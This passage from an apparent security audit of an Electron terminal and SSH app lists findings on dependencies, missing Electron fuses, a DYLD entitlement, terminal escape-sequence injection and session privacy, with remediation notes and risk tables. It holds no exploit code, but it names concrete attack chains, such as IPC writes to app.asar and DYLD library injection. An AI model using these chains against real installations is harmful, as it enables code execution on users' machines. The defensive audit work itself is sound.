**Source document:** `.planning/phases/04-defense-in-depth/04-FINDING-SCH-01-npm-dependency-audit.md`

#### SCH-02: Lifecycle Script Supply Chain

**Severity:** LOW
**Component:** `package-lock.json` (943 packages)

Clean supply chain. 8 of 943 packages (0.85%) have lifecycle scripts. Zero preinstall scripts across the entire tree. All 8 scripts are legitimate: native addon compilation (node-pty, ssh2, cpu-features, fsevents), official binary downloads (electron, esbuild), and platform detection (electron-winstaller). No production dependency downloads external resources during install. The project-level postinstall `chmod +x` on node-pty's spawn-helper is the minimum-necessary permission fix for documented upstream issue #850.

**Source document:** `.planning/phases/04-defense-in-depth/04-FINDING-SCH-02-postinstall-lifecycle-audit.md`

---

### Phase 5: Build Pipeline

#### SCH-03: Electron Fuses -- Zero Configured

**Severity:** HIGH overall, CRITICAL for ASAR compound chain
**Component:** `electron-builder.yml` (no `electronFuses` property)

Zero of seven security-relevant Electron fuses are configured. All remain at insecure defaults: RunAsNode enabled, ASAR integrity disabled, NODE_OPTIONS enabled, inspector arguments enabled. The `@electron/fuses@1.8.0` package exists as a transitive dependency of electron-builder but is never invoked. The tooling exists and is installed -- it simply is not used.

The ASAR integrity compound with `clave:write-file` (RCE-04) is the most critical interaction: renderer-triggered persistent code injection via IPC file write to app.asar with no integrity validation on next launch.

Remediation is trivial: add one `electronFuses` YAML block to `electron-builder.yml`. Zero code changes required.

**Source document:** `.planning/phases/05-build-pipeline/05-FINDING-SCH-03-electron-fuses.md`

#### SCH-04: Entitlements and Build Scripts

**Severity:** MEDIUM
**Component:** `build/entitlements.mac.plist`, `scripts/release.sh`

One unnecessary entitlement: `com.apple.security.cs.allow-dyld-environment-variables` enables `DYLD_INSERT_LIBRARIES` code injection against the signed binary. Only `allow-jit` and `allow-unsigned-executable-memory` are required for Electron. The unnecessary entitlement compounds with SCH-03 RunAsNode fuse default for two independent LOTL attack vectors.

Code signing and notarization are properly configured (positive finding). Build scripts are clean with one minor concern: `git add -A` in `release.sh` stages all files rather than version-bump files only.

**Source document:** `.planning/phases/05-build-pipeline/05-FINDING-SCH-04-entitlements-build-scripts.md`

---

### Phase 6: Differentiators

#### DIF-01: Terminal Output Injection via Escape Sequences

**Severity:** MEDIUM-HIGH (1.5x applicable to compound chains)
**Component:** `src/main/ipc-handlers/pty-handlers.ts:17-20`, `src/renderer/src/hooks/use-terminal.ts:166-167`

Raw PTY output reaches xterm.js `terminal.write()` with zero filtering at all three stages (main process, IPC channel, renderer). A `stripAnsi()` function exists but is applied only to a 500-character activity buffer for URL detection -- never to the terminal.write() data path.

The primary risk is the OSC 8 hyperlink compound chain with RCE-01: terminal output is a high-trust delivery channel where users are most likely to click links. The bidirectional device report feedback loop (DA1, DA2, DSR, DECRQSS) exists structurally but has low practical exploitability -- xterm.js 6.0.0 includes the CVE-2019-0542 fix and responses use constrained character sets. Not affected by CVE-2019-0542 (fixed in xterm.js 3.8.1).

**Source document:** `.planning/phases/06-differentiators/06-FINDING-DIF-01-terminal-injection.md`

#### DIF-02: Plugin Trust Model -- Read-Only (Positive Finding)

**Severity:** INFORMATIONAL / LOW
**Component:** `src/main/inventory/` (12 files, 8 scanners)

Positive security observation. All 8 inventory scanners confirmed as read-only metadata operations with zero code execution surface. Operations are limited to `fs.readFile()`, `JSON.parse()`, regex-based frontmatter extraction, and string operations. No `require()`, `import()`, `exec()`, `eval()`, or `spawn()` anywhere in the inventory system. Plugin code execution is entirely Claude Code's responsibility.

**Source document:** `.planning/phases/06-differentiators/06-FINDING-DIF-02-plugin-trust.md`

#### DIF-03: Session Data Privacy

**Severity:** MEDIUM
**Component:** `src/main/session-summarizer.ts`, `src/main/title-generator.ts`

Seven data capture mechanisms cataloged. The session summarizer sends truncated content (80 messages x 800 chars) to Anthropic's API -- user toggle exists, anti-injection defenses present (`--allowedTools ""`, `--max-turns 1`, XML sanitization). The title generator sends the first user message without truncation to the Anthropic API with no user-facing opt-out toggle -- consent gap.

No encryption at rest for any persistent session data (journal, usage cache). Standard macOS user-directory permissions apply. xterm.js scrollback buffer (10,000 lines) is volatile and not persisted to disk.

**Source document:** `.planning/phases/06-differentiators/06-FINDING-DIF-03-session-privacy.md`

---

## Risk Summary

### By Severity

| Severity | Count | Key Findings |
|----------|-------|-------------|
| CRITICAL | 10 | RCE-01 (openExternal), RCE-02a/b (SSH exec/injection), RCE-03a/b/c (PTY spawn/dangerousMode/.clave), RCE-04a/b/c (file read-image/write/read), SCH-03a (ASAR compound) |
| HIGH | 10 | RCE-02c/d (privateKeyPath/shell-write), RCE-03d (pty:write), RCE-04d/e (validatePath/avatar), NET-01 (OpenClaw ws://), NET-02a (plaintext token), SCH-01 (simple-git), SCH-03b (OnlyLoadAppFromAsar), DIF-01a (OSC 8 compound) |
| MEDIUM | 9 | NET-04 (CSP), SCH-03c/d/e (RunAsNode/NODE_OPTIONS/inspector), SCH-04 (DYLD entitlement), DIF-01b (terminal filtering), DIF-03a/b (summarizer/title-gen), NET-02b (privateKeyPath storage) |
| LOW | 6 | NET-03 (auto-updater), SCH-02 (lifecycle scripts), NET-02c (safeStorage), DIF-01c (feedback loop), DIF-03c (no encryption at rest), SCH-03f (cookie encryption) |
| INFORMATIONAL | 2 | DIF-02 (plugin read-only), Phase 1 IPC inventory |

### By Attack Vector

| Attack Vector | Findings | Prerequisite |
|---------------|----------|-------------|
| XSS in renderer | All Phase 2 findings (RCE-01 through RCE-04), NET-04, SCH-03a | Any XSS exploit (currently none known) |
| Malicious .clave workspace file | RCE-03a/b/c, RCE-01 (autoLaunchLocalhost) | User adds repository as workspace + clicks toolbar button |
| Network eavesdropping | NET-01, NET-02a | Attacker on same network segment |
| Local code execution | SCH-03c/d/e, SCH-04 | Pre-existing local access to machine |
| Compromised remote SSH host | RCE-01 (call site b), DIF-01 (remote terminal) | SSH connection to compromised server |
| Compromised npm registry | SCH-01 (simple-git CVEs) | Supply chain attack on dependency |

### Defense Inventory

| Defense Mechanism | Status | Effectiveness |
|-------------------|--------|--------------|
| contextIsolation: true | ACTIVE | Prevents prototype pollution from renderer to preload |
| nodeIntegration: false | ACTIVE | Prevents direct Node.js access from renderer |
| setWindowOpenHandler | ACTIVE | Correctly blocks non-http/https URLs via window.open() |
| safeStorage (SSH passwords) | ACTIVE | macOS Keychain encryption with fail-closed behavior |
| Auto-updater (autoDownload: false) | ACTIVE | User-initiated download; HTTPS + code signing verification |
| react-markdown (no rehype-raw) | ACTIVE | Prevents raw HTML rendering in Markdown |
| Code signing + notarization | ACTIVE | Apple notarization operational across 36+ releases |
| Plugin system read-only | ACTIVE | No code execution surface in inventory scanning |
| IPC sender verification | ABSENT | 0 of 18 handler files validate event.sender |
| IPC input validation | ABSENT | 20 of 24 T1 channels have no effective validation |
| Electron fuses | ABSENT | Zero of seven security-relevant fuses configured |
| ASAR integrity | ABSENT | No integrity validation on app.asar at load time |
| URL scheme validation on openExternal IPC | ABSENT | Exists on setWindowOpenHandler but not on IPC handler |
| .clave workspace trust model | ABSENT | No VS Code-style workspace trust prompting |
| OpenClaw TLS transport | ABSENT | Hardcoded ws://, no wss:// option |

---

## Appendix: Finding ID Index

For quick reference, every finding ID used in this document maps to its source analysis document:

| Finding ID | Source Document |
|-----------|-----------------|
| Phase 1 (Sandbox) | `.planning/phases/01-foundation-sandbox-ipc-surface/01-SANDBOX-ANALYSIS.md` |
| Phase 1 (IPC) | `.planning/phases/01-foundation-sandbox-ipc-surface/01-IPC-INVENTORY.md` |
| RCE-01 | `.planning/phases/02-critical-rce-vectors/02-FINDING-RCE-01-shell-openExternal.md` |
| RCE-02 | `.planning/phases/02-critical-rce-vectors/02-FINDING-RCE-02-ssh-injection.md` |
| RCE-03 | `.planning/phases/02-critical-rce-vectors/02-FINDING-RCE-03-pty-spawn.md` |
| RCE-04 | `.planning/phases/02-critical-rce-vectors/02-FINDING-RCE-04-file-handlers.md` |
| T1 Matrix | `.planning/phases/02-critical-rce-vectors/02-T1-COVERAGE-MATRIX.md` |
| NET-01 | `.planning/phases/03-data-exposure-network/03-FINDING-NET-01-openclaw-websocket.md` |
| NET-02 | `.planning/phases/03-data-exposure-network/03-FINDING-NET-02-credential-storage.md` |
| NET-03 | `.planning/phases/03-data-exposure-network/03-FINDING-NET-03-auto-updater.md` |
| NET-04 | `.planning/phases/03-data-exposure-network/03-FINDING-NET-04-csp-xss.md` |
| SCH-01 | `.planning/phases/04-defense-in-depth/04-FINDING-SCH-01-npm-dependency-audit.md` |
| SCH-02 | `.planning/phases/04-defense-in-depth/04-FINDING-SCH-02-postinstall-lifecycle-audit.md` |
| SCH-03 | `.planning/phases/05-build-pipeline/05-FINDING-SCH-03-electron-fuses.md` |
| SCH-04 | `.planning/phases/05-build-pipeline/05-FINDING-SCH-04-entitlements-build-scripts.md` |
| DIF-01 | `.planning/phases/06-differentiators/06-FINDING-DIF-01-terminal-injection.md` |
| DIF-02 | `.planning/phases/06-differentiators/06-FINDING-DIF-02-plugin-trust.md` |
| DIF-03 | `.planning/phases/06-differentiators/06-FINDING-DIF-03-session-privacy.md` |
